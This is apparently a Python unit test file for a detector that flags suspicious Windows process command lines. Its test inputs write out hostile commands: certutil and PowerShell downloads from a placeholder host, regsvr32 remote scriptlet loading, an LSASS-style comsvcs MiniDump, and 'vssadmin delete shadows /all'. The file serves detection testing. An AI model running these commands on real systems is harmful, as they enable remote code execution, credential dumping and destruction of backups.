import os, sys, unittest
sys.path.insert(0, os.path.dirname(__file__))
import lolbin_check as m

def rules(img, cmd, parent="C:\\Windows\\explorer.exe"):
    return {r[0] for r in m.check_row(dict(image=img, command_line=cmd, parent_image=parent))}

class T(unittest.TestCase):
    def test_certutil_download(self):
        self.assertIn("CERTUTIL-DOWNLOAD", rules(r"C:\Windows\System32\certutil.exe", "certutil -urlcache -f http://x/a a"))
    def test_certutil_hashfile_benign(self):
        self.assertEqual(rules(r"C:\Windows\System32\certutil.exe", "certutil -hashfile a SHA256"), set())
    def test_encoded_powershell(self):
        self.assertIn("POWERSHELL-ENCODED", rules("powershell.exe", "powershell -nop -enc " + "A" * 30))
    def test_plain_powershell_benign(self):
        self.assertEqual(rules("powershell.exe", "powershell Get-Process"), set())
    def test_ps_download_medium(self):
        self.assertIn("POWERSHELL-SUSPECT-ARGS", rules("powershell.exe", "powershell iwr http://x/a -o a"))
    def test_office_spawns_shell(self):
        self.assertIn("OFFICE-SPAWNS-SHELL", rules("cmd.exe", "cmd /c dir", parent=r"C:\Office\WINWORD.EXE"))
    def test_regsvr32_remote(self):
        self.assertIn("REGSVR32-REMOTE", rules("regsvr32.exe", "regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll"))
    def test_comsvcs_minidump(self):
        self.assertIn("RUNDLL32-MINIDUMP", rules("rundll32.exe", r"rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 624 C:\t\l.dmp full"))
    def test_shadow_delete(self):
        self.assertIn("SHADOW-DELETE", rules("vssadmin.exe", "vssadmin delete shadows /all"))
    def test_image_match_is_by_basename(self):
        self.assertEqual(rules(r"C:\Temp\notcertutil.exe", "-urlcache http://x"), set())
    def test_sample_file(self):
        import csv
        here = os.path.dirname(__file__)
        with open(os.path.join(here, "samples", "process-events.sample.csv"), newline="", encoding="utf-8") as fh:
            rows = list(csv.DictReader(fh))
        found = {f["rule"] for f in m.run(rows)}
        self.assertEqual(found, {"OFFICE-SPAWNS-SHELL", "CERTUTIL-DOWNLOAD", "POWERSHELL-ENCODED", "MSHTA-REMOTE", "SHADOW-DELETE", "BITSADMIN-TRANSFER"})
        self.assertEqual(m.main([os.path.join(here, "samples", "process-events.sample.csv")]), 1)
    def test_bad_columns(self):
        import tempfile
        with tempfile.NamedTemporaryFile("w", suffix=".csv", delete=False) as f:
            f.write("a,b\n1,2\n")
        try:
            self.assertEqual(m.main([f.name]), 2)
        finally:
            os.unlink(f.name)

if __name__ == "__main__":
    unittest.main()
